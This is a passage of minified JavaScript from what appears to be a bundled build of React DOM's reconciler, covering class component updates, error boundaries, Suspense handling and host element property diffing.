    ((s.payload = t),
      n != null && (s.callback = n),
      (t = yt(e, s, i)),
      t !== null && (Ae(t, e, i, r), Qr(t, e, i)));
  },
  enqueueReplaceState: function (e, t, n) {
    e = e._reactInternals;
    var r = fe(),
      i = wt(e),
      s = et(r, i);
    ((s.tag = 1),
      (s.payload = t),
      n != null && (s.callback = n),
      (t = yt(e, s, i)),
      t !== null && (Ae(t, e, i, r), Qr(t, e, i)));
  },
  enqueueForceUpdate: function (e, t) {
    e = e._reactInternals;
    var n = fe(),
      r = wt(e),
      i = et(n, r);
    ((i.tag = 2),
      t != null && (i.callback = t),
      (t = yt(e, i, r)),
      t !== null && (Ae(t, e, r, n), Qr(t, e, r)));
  },
};
function ma(e, t, n, r, i, s, o) {
  return (
    (e = e.stateNode),
    typeof e.shouldComponentUpdate == "function"
      ? e.shouldComponentUpdate(r, s, o)
      : t.prototype && t.prototype.isPureReactComponent
        ? !nr(n, r) || !nr(i, s)
        : !0
  );
}
function Mc(e, t, n) {
  var r = !1,
    i = St,
    s = t.contextType;
  return (
    typeof s == "object" && s !== null
      ? (s = Me(s))
      : ((i = ge(t) ? At : ce.current),
        (r = t.contextTypes),
        (s = (r = r != null) ? mn(e, i) : St)),
    (t = new t(n, s)),
    (e.memoizedState = t.state !== null && t.state !== void 0 ? t.state : null),
    (t.updater = zl),
    (e.stateNode = t),
    (t._reactInternals = e),
    r &&
      ((e = e.stateNode),
      (e.__reactInternalMemoizedUnmaskedChildContext = i),
      (e.__reactInternalMemoizedMaskedChildContext = s)),
    t
  );
}
function va(e, t, n, r) {
  ((e = t.state),
    typeof t.componentWillReceiveProps == "function" &&
      t.componentWillReceiveProps(n, r),
    typeof t.UNSAFE_componentWillReceiveProps == "function" &&
      t.UNSAFE_componentWillReceiveProps(n, r),
    t.state !== e && zl.enqueueReplaceState(t, t.state, null));
}
function is(e, t, n, r) {
  var i = e.stateNode;
  ((i.props = n), (i.state = e.memoizedState), (i.refs = {}), Xs(e));
  var s = t.contextType;
  (typeof s == "object" && s !== null
    ? (i.context = Me(s))
    : ((s = ge(t) ? At : ce.current), (i.context = mn(e, s))),
    (i.state = e.memoizedState),
    (s = t.getDerivedStateFromProps),
    typeof s == "function" && (ls(e, t, s, n), (i.state = e.memoizedState)),
    typeof t.getDerivedStateFromProps == "function" ||
      typeof i.getSnapshotBeforeUpdate == "function" ||
      (typeof i.UNSAFE_componentWillMount != "function" &&
        typeof i.componentWillMount != "function") ||
      ((t = i.state),
      typeof i.componentWillMount == "function" && i.componentWillMount(),
      typeof i.UNSAFE_componentWillMount == "function" &&
        i.UNSAFE_componentWillMount(),
      t !== i.state && zl.enqueueReplaceState(i, i.state, null),
      xl(e, n, i, r),
      (i.state = e.memoizedState)),
    typeof i.componentDidMount == "function" && (e.flags |= 4194308));
}
function yn(e, t) {
  try {
    var n = "",
      r = t;
    do ((n += nf(r)), (r = r.return));
    while (r);
    var i = n;
  } catch (s) {
    i =
      `
Error generating stack: ` +
      s.message +
      `
` +
      s.stack;
  }
  return { value: e, source: t, stack: i, digest: null };
}
function gi(e, t, n) {
  return { value: e, source: null, stack: n ?? null, digest: t ?? null };
}
function ss(e, t) {
  try {
    console.error(t.value);
  } catch (n) {
    setTimeout(function () {
      throw n;
    });
  }
}
var Rh = typeof WeakMap == "function" ? WeakMap : Map;
function Tc(e, t, n) {
  ((n = et(-1, n)), (n.tag = 3), (n.payload = { element: null }));
  var r = t.value;
  return (
    (n.callback = function () {
      (kl || ((kl = !0), (vs = r)), ss(e, t));
    }),
    n
  );
}
function $c(e, t, n) {
  ((n = et(-1, n)), (n.tag = 3));
  var r = e.type.getDerivedStateFromError;
  if (typeof r == "function") {
    var i = t.value;
    ((n.payload = function () {
      return r(i);
    }),
      (n.callback = function () {
        ss(e, t);
      }));
  }
  var s = e.stateNode;
  return (
    s !== null &&
      typeof s.componentDidCatch == "function" &&
      (n.callback = function () {
        (ss(e, t),
          typeof r != "function" &&
            (jt === null ? (jt = new Set([this])) : jt.add(this)));
        var o = t.stack;
        this.componentDidCatch(t.value, {
          componentStack: o !== null ? o : "",
        });
      }),
    n
  );
}
function xa(e, t, n) {
  var r = e.pingCache;
  if (r === null) {
    r = e.pingCache = new Rh();
    var i = new Set();
    r.set(t, i);
  } else ((i = r.get(t)), i === void 0 && ((i = new Set()), r.set(t, i)));
  i.has(n) || (i.add(n), (e = Hh.bind(null, e, t, n)), t.then(e, e));
}
function ga(e) {
  do {
    var t;
    if (
      ((t = e.tag === 13) &&
        ((t = e.memoizedState), (t = t !== null ? t.dehydrated !== null : !0)),
      t)
    )
      return e;
    e = e.return;
  } while (e !== null);
  return null;
}
function ya(e, t, n, r, i) {
  return e.mode & 1
    ? ((e.flags |= 65536), (e.lanes = i), e)
    : (e === t
        ? (e.flags |= 65536)
        : ((e.flags |= 128),
          (n.flags |= 131072),
          (n.flags &= -52805),
          n.tag === 1 &&
            (n.alternate === null
              ? (n.tag = 17)
              : ((t = et(-1, 1)), (t.tag = 2), yt(n, t, 1))),
          (n.lanes |= 1)),
      e);
}
var Mh = st.ReactCurrentOwner,
  ve = !1;
function de(e, t, n, r) {
  t.child = e === null ? ac(t, null, n, r) : xn(t, e.child, n, r);
}
function ja(e, t, n, r, i) {
  n = n.render;
  var s = t.ref;
  return (
    dn(t, i),
    (r = to(e, t, n, r, s, i)),
    (n = no()),
    e !== null && !ve
      ? ((t.updateQueue = e.updateQueue),
        (t.flags &= -2053),
        (e.lanes &= ~i),
        lt(e, t, i))
      : (b && n && Us(t), (t.flags |= 1), de(e, t, r, i), t.child)
  );
}
function wa(e, t, n, r, i) {
  if (e === null) {
    var s = n.type;
    return typeof s == "function" &&
      !ho(s) &&
      s.defaultProps === void 0 &&
      n.compare === null &&
      n.defaultProps === void 0
      ? ((t.tag = 15), (t.type = s), Ic(e, t, s, r, i))
      : ((e = Jr(n.type, null, r, t, t.mode, i)),
        (e.ref = t.ref),
        (e.return = t),
        (t.child = e));
  }
  if (((s = e.child), !(e.lanes & i))) {
    var o = s.memoizedProps;
    if (
      ((n = n.compare), (n = n !== null ? n : nr), n(o, r) && e.ref === t.ref)
    )
      return lt(e, t, i);
  }
  return (
    (t.flags |= 1),
    (e = kt(s, r)),
    (e.ref = t.ref),
    (e.return = t),
    (t.child = e)
  );
}
function Ic(e, t, n, r, i) {
  if (e !== null) {
    var s = e.memoizedProps;
    if (nr(s, r) && e.ref === t.ref)
      if (((ve = !1), (t.pendingProps = r = s), (e.lanes & i) !== 0))
        e.flags & 131072 && (ve = !0);
      else return ((t.lanes = e.lanes), lt(e, t, i));
  }
  return os(e, t, n, r, i);
}
function Bc(e, t, n) {
  var r = t.pendingProps,
    i = r.children,
    s = e !== null ? e.memoizedState : null;
  if (r.mode === "hidden")
    if (!(t.mode & 1))
      ((t.memoizedState = { baseLanes: 0, cachePool: null, transitions: null }),
        A(sn, je),
        (je |= n));
    else {
      if (!(n & 1073741824))
        return (
          (e = s !== null ? s.baseLanes | n : n),
          (t.lanes = t.childLanes = 1073741824),
          (t.memoizedState = {
            baseLanes: e,
            cachePool: null,
            transitions: null,
          }),
          (t.updateQueue = null),
          A(sn, je),
          (je |= e),
          null
        );
      ((t.memoizedState = { baseLanes: 0, cachePool: null, transitions: null }),
        (r = s !== null ? s.baseLanes : n),
        A(sn, je),
        (je |= r));
    }
  else
    (s !== null ? ((r = s.baseLanes | n), (t.memoizedState = null)) : (r = n),
      A(sn, je),
      (je |= r));
  return (de(e, t, i, n), t.child);
}
function zc(e, t) {
  var n = t.ref;
  ((e === null && n !== null) || (e !== null && e.ref !== n)) &&
    ((t.flags |= 512), (t.flags |= 2097152));
}
function os(e, t, n, r, i) {
  var s = ge(n) ? At : ce.current;
  return (
    (s = mn(t, s)),
    dn(t, i),
    (n = to(e, t, n, r, s, i)),
    (r = no()),
    e !== null && !ve
      ? ((t.updateQueue = e.updateQueue),
        (t.flags &= -2053),
        (e.lanes &= ~i),
        lt(e, t, i))
      : (b && r && Us(t), (t.flags |= 1), de(e, t, n, i), t.child)
  );
}
function ka(e, t, n, r, i) {
  if (ge(n)) {
    var s = !0;
    fl(t);
  } else s = !1;
  if ((dn(t, i), t.stateNode === null))
    (Kr(e, t), Mc(t, n, r), is(t, n, r, i), (r = !0));
  else if (e === null) {
    var o = t.stateNode,
      a = t.memoizedProps;
    o.props = a;
    var u = o.context,
      c = n.contextType;
    typeof c == "object" && c !== null
      ? (c = Me(c))
      : ((c = ge(n) ? At : ce.current), (c = mn(t, c)));
    var h = n.getDerivedStateFromProps,
      f =
        typeof h == "function" ||
        typeof o.getSnapshotBeforeUpdate == "function";
    (f ||
      (typeof o.UNSAFE_componentWillReceiveProps != "function" &&
        typeof o.componentWillReceiveProps != "function") ||
      ((a !== r || u !== c) && va(t, o, r, c)),
      (ct = !1));
    var v = t.memoizedState;
    ((o.state = v),
      xl(t, r, o, i),
      (u = t.memoizedState),
      a !== r || v !== u || xe.current || ct
        ? (typeof h == "function" && (ls(t, n, h, r), (u = t.memoizedState)),
          (a = ct || ma(t, n, a, r, v, u, c))
            ? (f ||
                (typeof o.UNSAFE_componentWillMount != "function" &&
                  typeof o.componentWillMount != "function") ||
                (typeof o.componentWillMount == "function" &&
                  o.componentWillMount(),
                typeof o.UNSAFE_componentWillMount == "function" &&
                  o.UNSAFE_componentWillMount()),
              typeof o.componentDidMount == "function" && (t.flags |= 4194308))
            : (typeof o.componentDidMount == "function" && (t.flags |= 4194308),
              (t.memoizedProps = r),
              (t.memoizedState = u)),
          (o.props = r),
          (o.state = u),
          (o.context = c),
          (r = a))
        : (typeof o.componentDidMount == "function" && (t.flags |= 4194308),
          (r = !1)));
  } else {
    ((o = t.stateNode),
      cc(e, t),
      (a = t.memoizedProps),
      (c = t.type === t.elementType ? a : Ie(t.type, a)),
      (o.props = c),
      (f = t.pendingProps),
      (v = o.context),
      (u = n.contextType),
      typeof u == "object" && u !== null
        ? (u = Me(u))
        : ((u = ge(n) ? At : ce.current), (u = mn(t, u))));
    var y = n.getDerivedStateFromProps;
    ((h =
      typeof y == "function" ||
      typeof o.getSnapshotBeforeUpdate == "function") ||
      (typeof o.UNSAFE_componentWillReceiveProps != "function" &&
        typeof o.componentWillReceiveProps != "function") ||
      ((a !== f || v !== u) && va(t, o, r, u)),
      (ct = !1),
      (v = t.memoizedState),
      (o.state = v),
      xl(t, r, o, i));
    var j = t.memoizedState;
    a !== f || v !== j || xe.current || ct
      ? (typeof y == "function" && (ls(t, n, y, r), (j = t.memoizedState)),
        (c = ct || ma(t, n, c, r, v, j, u) || !1)
          ? (h ||
              (typeof o.UNSAFE_componentWillUpdate != "function" &&
                typeof o.componentWillUpdate != "function") ||
              (typeof o.componentWillUpdate == "function" &&
                o.componentWillUpdate(r, j, u),
              typeof o.UNSAFE_componentWillUpdate == "function" &&
                o.UNSAFE_componentWillUpdate(r, j, u)),
            typeof o.componentDidUpdate == "function" && (t.flags |= 4),
            typeof o.getSnapshotBeforeUpdate == "function" && (t.flags |= 1024))
          : (typeof o.componentDidUpdate != "function" ||
              (a === e.memoizedProps && v === e.memoizedState) ||
              (t.flags |= 4),
            typeof o.getSnapshotBeforeUpdate != "function" ||
              (a === e.memoizedProps && v === e.memoizedState) ||
              (t.flags |= 1024),
            (t.memoizedProps = r),
            (t.memoizedState = j)),
        (o.props = r),
        (o.state = j),
        (o.context = u),
        (r = c))
      : (typeof o.componentDidUpdate != "function" ||
          (a === e.memoizedProps && v === e.memoizedState) ||
          (t.flags |= 4),
        typeof o.getSnapshotBeforeUpdate != "function" ||
          (a === e.memoizedProps && v === e.memoizedState) ||
          (t.flags |= 1024),
        (r = !1));
  }
  return as(e, t, n, r, s, i);
}
function as(e, t, n, r, i, s) {
  zc(e, t);
  var o = (t.flags & 128) !== 0;
  if (!r && !o) return (i && oa(t, n, !1), lt(e, t, s));
  ((r = t.stateNode), (Mh.current = t));
  var a =
    o && typeof n.getDerivedStateFromError != "function" ? null : r.render();
  return (
    (t.flags |= 1),
    e !== null && o
      ? ((t.child = xn(t, e.child, null, s)), (t.child = xn(t, null, a, s)))
      : de(e, t, a, s),
    (t.memoizedState = r.state),
    i && oa(t, n, !0),
    t.child
  );
}
function Fc(e) {
  var t = e.stateNode;
  (t.pendingContext
    ? sa(e, t.pendingContext, t.pendingContext !== t.context)
    : t.context && sa(e, t.context, !1),
    Gs(e, t.containerInfo));
}
function Na(e, t, n, r, i) {
  return (vn(), Vs(i), (t.flags |= 256), de(e, t, n, r), t.child);
}
var us = { dehydrated: null, treeContext: null, retryLane: 0 };
function cs(e) {
  return { baseLanes: e, cachePool: null, transitions: null };
}
function Ac(e, t, n) {
  var r = t.pendingProps,
    i = H.current,
    s = !1,
    o = (t.flags & 128) !== 0,
    a;
  if (
    ((a = o) ||
      (a = e !== null && e.memoizedState === null ? !1 : (i & 2) !== 0),
    a
      ? ((s = !0), (t.flags &= -129))
      : (e === null || e.memoizedState !== null) && (i |= 1),
    A(H, i & 1),
    e === null)
  )
    return (
      ns(t),
      (e = t.memoizedState),
      e !== null && ((e = e.dehydrated), e !== null)
        ? (t.mode & 1
            ? e.data === "$!"
              ? (t.lanes = 8)
              : (t.lanes = 1073741824)
            : (t.lanes = 1),
          null)
        : ((o = r.children),
          (e = r.fallback),
          s
            ? ((r = t.mode),
              (s = t.child),
              (o = { mode: "hidden", children: o }),
              !(r & 1) && s !== null
                ? ((s.childLanes = 0), (s.pendingProps = o))
                : (s = Dl(o, r, 0, null)),
              (e = Ft(e, r, n, null)),
              (s.return = t),
              (e.return = t),
              (s.sibling = e),
              (t.child = s),
              (t.child.memoizedState = cs(n)),
              (t.memoizedState = us),
              e)
            : io(t, o))
    );
  if (((i = e.memoizedState), i !== null && ((a = i.dehydrated), a !== null)))
    return Th(e, t, o, r, a, i, n);
  if (s) {
    ((s = r.fallback), (o = t.mode), (i = e.child), (a = i.sibling));
    var u = { mode: "hidden", children: r.children };
    return (
      !(o & 1) && t.child !== i
        ? ((r = t.child),
          (r.childLanes = 0),
          (r.pendingProps = u),
          (t.deletions = null))
        : ((r = kt(i, u)), (r.subtreeFlags = i.subtreeFlags & 14680064)),
      a !== null ? (s = kt(a, s)) : ((s = Ft(s, o, n, null)), (s.flags |= 2)),
      (s.return = t),
      (r.return = t),
      (r.sibling = s),
      (t.child = r),
      (r = s),
      (s = t.child),
      (o = e.child.memoizedState),
      (o =
        o === null
          ? cs(n)
          : {
              baseLanes: o.baseLanes | n,
              cachePool: null,
              transitions: o.transitions,
            }),
      (s.memoizedState = o),
      (s.childLanes = e.childLanes & ~n),
      (t.memoizedState = us),
      r
    );
  }
  return (
    (s = e.child),
    (e = s.sibling),
    (r = kt(s, { mode: "visible", children: r.children })),
    !(t.mode & 1) && (r.lanes = n),
    (r.return = t),
    (r.sibling = null),
    e !== null &&
      ((n = t.deletions),
      n === null ? ((t.deletions = [e]), (t.flags |= 16)) : n.push(e)),
    (t.child = r),
    (t.memoizedState = null),
    r
  );
}
function io(e, t) {
  return (
    (t = Dl({ mode: "visible", children: t }, e.mode, 0, null)),
    (t.return = e),
    (e.child = t)
  );
}
function Br(e, t, n, r) {
  return (
    r !== null && Vs(r),
    xn(t, e.child, null, n),
    (e = io(t, t.pendingProps.children)),
    (e.flags |= 2),
    (t.memoizedState = null),
    e
  );
}
function Th(e, t, n, r, i, s, o) {
  if (n)
    return t.flags & 256
      ? ((t.flags &= -257), (r = gi(Error(S(422)))), Br(e, t, o, r))
      : t.memoizedState !== null
        ? ((t.child = e.child), (t.flags |= 128), null)
        : ((s = r.fallback),
          (i = t.mode),
          (r = Dl({ mode: "visible", children: r.children }, i, 0, null)),
          (s = Ft(s, i, o, null)),
          (s.flags |= 2),
          (r.return = t),
          (s.return = t),
          (r.sibling = s),
          (t.child = r),
          t.mode & 1 && xn(t, e.child, null, o),
          (t.child.memoizedState = cs(o)),
          (t.memoizedState = us),
          s);
  if (!(t.mode & 1)) return Br(e, t, o, null);
  if (i.data === "$!") {
    if (((r = i.nextSibling && i.nextSibling.dataset), r)) var a = r.dgst;
    return (
      (r = a),
      (s = Error(S(419))),
      (r = gi(s, r, void 0)),
      Br(e, t, o, r)
    );
  }
  if (((a = (o & e.childLanes) !== 0), ve || a)) {
    if (((r = re), r !== null)) {
      switch (o & -o) {
        case 4:
          i = 2;
          break;
        case 16:
          i = 8;
          break;
        case 64:
        case 128:
        case 256:
        case 512:
        case 1024:
        case 2048:
        case 4096:
        case 8192:
        case 16384:
        case 32768:
        case 65536:
        case 131072:
        case 262144:
        case 524288:
        case 1048576:
        case 2097152:
        case 4194304:
        case 8388608:
        case 16777216:
        case 33554432:
        case 67108864:
          i = 32;
          break;
        case 536870912:
          i = 268435456;
          break;
        default:
          i = 0;
      }
      ((i = i & (r.suspendedLanes | o) ? 0 : i),
        i !== 0 &&
          i !== s.retryLane &&
          ((s.retryLane = i), rt(e, i), Ae(r, e, i, -1)));
    }
    return (fo(), (r = gi(Error(S(421)))), Br(e, t, o, r));
  }
  return i.data === "$?"
    ? ((t.flags |= 128),
      (t.child = e.child),
      (t = Vh.bind(null, e)),
      (i._reactRetry = t),
      null)
    : ((e = s.treeContext),
      (we = gt(i.nextSibling)),
      (ke = t),
      (b = !0),
      (ze = null),
      e !== null &&
        ((Ee[Le++] = Je),
        (Ee[Le++] = Ze),
        (Ee[Le++] = Dt),
        (Je = e.id),
        (Ze = e.overflow),
        (Dt = t)),
      (t = io(t, r.children)),
      (t.flags |= 4096),
      t);
}
function Sa(e, t, n) {
  e.lanes |= t;
  var r = e.alternate;
  (r !== null && (r.lanes |= t), rs(e.return, t, n));
}
function yi(e, t, n, r, i) {
  var s = e.memoizedState;
  s === null
    ? (e.memoizedState = {
        isBackwards: t,
        rendering: null,
        renderingStartTime: 0,
        last: r,
        tail: n,
        tailMode: i,
      })
    : ((s.isBackwards = t),
      (s.rendering = null),
      (s.renderingStartTime = 0),
      (s.last = r),
      (s.tail = n),
      (s.tailMode = i));
}
function Dc(e, t, n) {
  var r = t.pendingProps,
    i = r.revealOrder,
    s = r.tail;
  if ((de(e, t, r.children, n), (r = H.current), r & 2))
    ((r = (r & 1) | 2), (t.flags |= 128));
  else {
    if (e !== null && e.flags & 128)
      e: for (e = t.child; e !== null; ) {
        if (e.tag === 13) e.memoizedState !== null && Sa(e, n, t);
        else if (e.tag === 19) Sa(e, n, t);
        else if (e.child !== null) {
          ((e.child.return = e), (e = e.child));
          continue;
        }
        if (e === t) break e;
        for (; e.sibling === null; ) {
          if (e.return === null || e.return === t) break e;
          e = e.return;
        }
        ((e.sibling.return = e.return), (e = e.sibling));
      }
    r &= 1;
  }
  if ((A(H, r), !(t.mode & 1))) t.memoizedState = null;
  else
    switch (i) {
      case "forwards":
        for (n = t.child, i = null; n !== null; )
          ((e = n.alternate),
            e !== null && gl(e) === null && (i = n),
            (n = n.sibling));
        ((n = i),
          n === null
            ? ((i = t.child), (t.child = null))
            : ((i = n.sibling), (n.sibling = null)),
          yi(t, !1, i, n, s));
        break;
      case "backwards":
        for (n = null, i = t.child, t.child = null; i !== null; ) {
          if (((e = i.alternate), e !== null && gl(e) === null)) {
            t.child = i;
            break;
          }
          ((e = i.sibling), (i.sibling = n), (n = i), (i = e));
        }
        yi(t, !0, n, null, s);
        break;
      case "together":
        yi(t, !1, null, null, void 0);
        break;
      default:
        t.memoizedState = null;
    }
  return t.child;
}
function Kr(e, t) {
  !(t.mode & 1) &&
    e !== null &&
    ((e.alternate = null), (t.alternate = null), (t.flags |= 2));
}
function lt(e, t, n) {
  if (
    (e !== null && (t.dependencies = e.dependencies),
    (Wt |= t.lanes),
    !(n & t.childLanes))
  )
    return null;
  if (e !== null && t.child !== e.child) throw Error(S(153));
  if (t.child !== null) {
    for (
      e = t.child, n = kt(e, e.pendingProps), t.child = n, n.return = t;
      e.sibling !== null;
    )
      ((e = e.sibling),
        (n = n.sibling = kt(e, e.pendingProps)),
        (n.return = t));
    n.sibling = null;
  }
  return t.child;
}
function $h(e, t, n) {
  switch (t.tag) {
    case 3:
      (Fc(t), vn());
      break;
    case 5:
      dc(t);
      break;
    case 1:
      ge(t.type) && fl(t);
      break;
    case 4:
      Gs(t, t.stateNode.containerInfo);
      break;
    case 10:
      var r = t.type._context,
        i = t.memoizedProps.value;
      (A(ml, r._currentValue), (r._currentValue = i));
      break;
    case 13:
      if (((r = t.memoizedState), r !== null))
        return r.dehydrated !== null
          ? (A(H, H.current & 1), (t.flags |= 128), null)
          : n & t.child.childLanes
            ? Ac(e, t, n)
            : (A(H, H.current & 1),
              (e = lt(e, t, n)),
              e !== null ? e.sibling : null);
      A(H, H.current & 1);
      break;
    case 19:
      if (((r = (n & t.childLanes) !== 0), e.flags & 128)) {
        if (r) return Dc(e, t, n);
        t.flags |= 128;
      }
      if (
        ((i = t.memoizedState),
        i !== null &&
          ((i.rendering = null), (i.tail = null), (i.lastEffect = null)),
        A(H, H.current),
        r)
      )
        break;
      return null;
    case 22:
    case 23:
      return ((t.lanes = 0), Bc(e, t, n));
  }
  return lt(e, t, n);
}
var Oc, ds, Wc, bc;
Oc = function (e, t) {
  for (var n = t.child; n !== null; ) {
    if (n.tag === 5 || n.tag === 6) e.appendChild(n.stateNode);
    else if (n.tag !== 4 && n.child !== null) {
      ((n.child.return = n), (n = n.child));
      continue;
    }
    if (n === t) break;
    for (; n.sibling === null; ) {
      if (n.return === null || n.return === t) return;
      n = n.return;
    }
    ((n.sibling.return = n.return), (n = n.sibling));
  }
};
ds = function () {};
Wc = function (e, t, n, r) {
  var i = e.memoizedProps;
  if (i !== r) {
    ((e = t.stateNode), Bt(Qe.current));
    var s = null;
    switch (n) {
      case "input":
        ((i = $i(e, i)), (r = $i(e, r)), (s = []));
        break;
      case "select":
        ((i = Q({}, i, { value: void 0 })),
          (r = Q({}, r, { value: void 0 })),
          (s = []));
        break;
      case "textarea":
        ((i = zi(e, i)), (r = zi(e, r)), (s = []));
        break;
      default:
        typeof i.onClick != "function" &&
          typeof r.onClick == "function" &&
          (e.onclick = cl);
    }
    Ai(n, r);
    var o;
    n = null;
    for (c in i)
      if (!r.hasOwnProperty(c) && i.hasOwnProperty(c) && i[c] != null)
        if (c === "style") {
          var a = i[c];
          for (o in a) a.hasOwnProperty(o) && (n || (n = {}), (n[o] = ""));
        } else
          c !== "dangerouslySetInnerHTML" &&
            c !== "children" &&
            c !== "suppressContentEditableWarning" &&
            c !== "suppressHydrationWarning" &&
            c !== "autoFocus" &&
            (Kn.hasOwnProperty(c)
              ? s || (s = [])
              : (s = s || []).push(c, null));
    for (c in r) {
      var u = r[c];
      if (
        ((a = i != null ? i[c] : void 0),
        r.hasOwnProperty(c) && u !== a && (u != null || a != null))
      )
        if (c === "style")
          if (a) {
            for (o in a)
              !a.hasOwnProperty(o) ||
                (u && u.hasOwnProperty(o)) ||
                (n || (n = {}), (n[o] = ""));
            for (o in u)
              u.hasOwnProperty(o) &&
                a[o] !== u[o] &&
                (n || (n = {}), (n[o] = u[o]));
          } else (n || (s || (s = []), s.push(c, n)), (n = u));
        else
          c === "dangerouslySetInnerHTML"
            ? ((u = u ? u.__html : void 0),
              (a = a ? a.__html : void 0),
              u != null && a !== u && (s = s || []).push(c, u))
            : c === "children"
              ? (typeof u != "string" && typeof u != "number") ||
                (s = s || []).push(c, "" + u)
              : c !== "suppressContentEditableWarning" &&
                c !== "suppressHydrationWarning" &&
                (Kn.hasOwnProperty(c)
                  ? (u != null && c === "onScroll" && O("scroll", e),
                    s || a === u || (s = []))
                  : (s = s || []).push(c, u));
    }
    n && (s = s || []).push("style", n);
    var c = s;
    (t.updateQueue = c) && (t.flags |= 4);
  }
};
bc = function (e, t, n, r) {
  n !== r && (t.flags |= 4);
};
function $n(e, t) {
  if (!b)
    switch (e.tailMode) {
      case "hidden":
        t = e.tail;
        for (var n = null; t !== null; )
          (t.alternate !== null && (n = t), (t = t.sibling));
        n === null ? (e.tail = null) : (n.sibling = null);
        break;
      case "collapsed":
        n = e.tail;
        for (var r = null; n !== null; )
          (n.alternate !== null && (r = n), (n = n.sibling));
        r === null
          ? t || e.tail === null
            ? (e.tail = null)
            : (e.tail.sibling = null)
          : (r.sibling = null);
    }
}
function ae(e) {
  var t = e.alternate !== null && e.alternate.child === e.child,
    n = 0,
    r = 0;
  if (t)
    for (var i = e.child; i !== null; )
      ((n |= i.lanes | i.childLanes),
        (r |= i.subtreeFlags & 14680064),
        (r |= i.flags & 14680064),
        (i.return = e),
        (i = i.sibling));
  else
    for (i = e.child; i !== null; )
      ((n |= i.lanes | i.childLanes),
        (r |= i.subtreeFlags),
        (r |= i.flags),
        (i.return = e),
        (i = i.sibling));
  return ((e.subtreeFlags |= r), (e.childLanes = n), t);
}
function Ih(e, t, n) {
  var r = t.pendingProps;
  switch ((Hs(t), t.tag)) {
    case 2:
    case 16:
    case 15:
    case 0:
    case 11:
    case 7:
    case 8:
    case 12:
    case 9:
    case 14:
      return (ae(t), null);
    case 1:
      return (ge(t.type) && dl(), ae(t), null);
    case 3:
      return (
        (r = t.stateNode),
        gn(),
        W(xe),
        W(ce),
        Zs(),
        r.pendingContext &&
          ((r.context = r.pendingContext), (r.pendingContext = null)),
        (e === null || e.child === null) &&
          ($r(t)
            ? (t.flags |= 4)
            : e === null ||
              (e.memoizedState.isDehydrated && !(t.flags & 256)) ||
              ((t.flags |= 1024), ze !== null && (ys(ze), (ze = null)))),
        ds(e, t),
        ae(t),
        null
      );
    case 5:
      Js(t);
      var i = Bt(or.current);
      if (((n = t.type), e !== null && t.stateNode != null))
        (Wc(e, t, n, r, i),
          e.ref !== t.ref && ((t.flags |= 512), (t.flags |= 2097152)));
      else {
        if (!r) {
          if (t.stateNode === null) throw Error(S(166));
          return (ae(t), null);
        }
        if (((e = Bt(Qe.current)), $r(t))) {
          ((r = t.stateNode), (n = t.type));
          var s = t.memoizedProps;
          switch (((r[He] = t), (r[ir] = s), (e = (t.mode & 1) !== 0), n)) {
            case "dialog":
              (O("cancel", r), O("close", r));
              break;
            case "iframe":
            case "object":
            case "embed":
              O("load", r);
              break;
            case "video":
            case "audio":
              for (i = 0; i < Dn.length; i++) O(Dn[i], r);
              break;
            case "source":
              O("error", r);
              break;
            case "img":
            case "image":
            case "link":
              (O("error", r), O("load", r));
              break;
            case "details":
              O("toggle", r);
              break;
            case "input":
              ($o(r, s), O("invalid", r));
              break;
            case "select":
              ((r._wrapperState = { wasMultiple: !!s.multiple }),
                O("invalid", r));
              break;
            case "textarea":
              (Bo(r, s), O("invalid", r));
          }
          (Ai(n, s), (i = null));
          for (var o in s)
            if (s.hasOwnProperty(o)) {
              var a = s[o];
              o === "children"
                ? typeof a == "string"
                  ? r.textContent !== a &&
                    (s.suppressHydrationWarning !== !0 &&
                      Tr(r.textContent, a, e),
                    (i = ["children", a]))
                  : typeof a == "number" &&
                    r.textContent !== "" + a &&
                    (s.suppressHydrationWarning !== !0 &&
                      Tr(r.textContent, a, e),
                    (i = ["children", "" + a]))
                : Kn.hasOwnProperty(o) &&
                  a != null &&
                  o === "onScroll" &&
                  O("scroll", r);
            }
          switch (n) {
            case "input":
              (Sr(r), Io(r, s, !0));
              break;
            case "textarea":
              (Sr(r), zo(r));
              break;
            case "select":
            case "option":
              break;
            default:
              typeof s.onClick == "function" && (r.onclick = cl);
          }
          ((r = i), (t.updateQueue = r), r !== null && (t.flags |= 4));
        } else {
          ((o = i.nodeType === 9 ? i : i.ownerDocument),
            e === "http://www.w3.org/1999/xhtml" && (e = vu(n)),
            e === "http://www.w3.org/1999/xhtml"
              ? n === "script"
                ? ((e = o.createElement("div")),
                  (e.innerHTML = "<script><\/script>"),
                  (e = e.removeChild(e.firstChild)))
                : typeof r.is == "string"
                  ? (e = o.createElement(n, { is: r.is }))
                  : ((e = o.createElement(n)),
                    n === "select" &&
                      ((o = e),
                      r.multiple
                        ? (o.multiple = !0)
                        : r.size && (o.size = r.size)))
              : (e = o.createElementNS(e, n)),
            (e[He] = t),
            (e[ir] = r),
            Oc(e, t, !1, !1),
            (t.stateNode = e));
          e: {
            switch (((o = Di(n, r)), n)) {
              case "dialog":
                (O("cancel", e), O("close", e), (i = r));
                break;
              case "iframe":
              case "object":
              case "embed":
                (O("load", e), (i = r));
                break;
              case "video":
              case "audio":
                for (i = 0; i < Dn.length; i++) O(Dn[i], e);
                i = r;
                break;
              case "source":
                (O("error", e), (i = r));
                break;
              case "img":
              case "image":
              case "link":
                (O("error", e), O("load", e), (i = r));
                break;
              case "details":
                (O("toggle", e), (i = r));
                break;
              case "input":
                ($o(e, r), (i = $i(e, r)), O("invalid", e));
                break;
              case "option":
                i = r;
                break;
              case "select":
                ((e._wrapperState = { wasMultiple: !!r.multiple }),
                  (i = Q({}, r, { value: void 0 })),
                  O("invalid", e));
                break;
              case "textarea":
                (Bo(e, r), (i = zi(e, r)), O("invalid", e));
                break;
              default:
                i = r;
            }
            (Ai(n, i), (a = i));
            for (s in a)
              if (a.hasOwnProperty(s)) {
                var u = a[s];
                s === "style"
                  ? yu(e, u)
                  : s === "dangerouslySetInnerHTML"
                    ? ((u = u ? u.__html : void 0), u != null && xu(e, u))
                    : s === "children"
                      ? typeof u == "string"
                        ? (n !== "textarea" || u !== "") && Xn(e, u)
                        : typeof u == "number" && Xn(e, "" + u)
                      : s !== "suppressContentEditableWarning" &&
                        s !== "suppressHydrationWarning" &&
                        s !== "autoFocus" &&
                        (Kn.hasOwnProperty(s)
                          ? u != null && s === "onScroll" && O("scroll", e)
                          : u != null && Ps(e, s, u, o));
              }
            switch (n) {
              case "input":
                (Sr(e), Io(e, r, !1));
                break;
              case "textarea":
                (Sr(e), zo(e));
                break;
              case "option":
                r.value != null && e.setAttribute("value", "" + Nt(r.value));
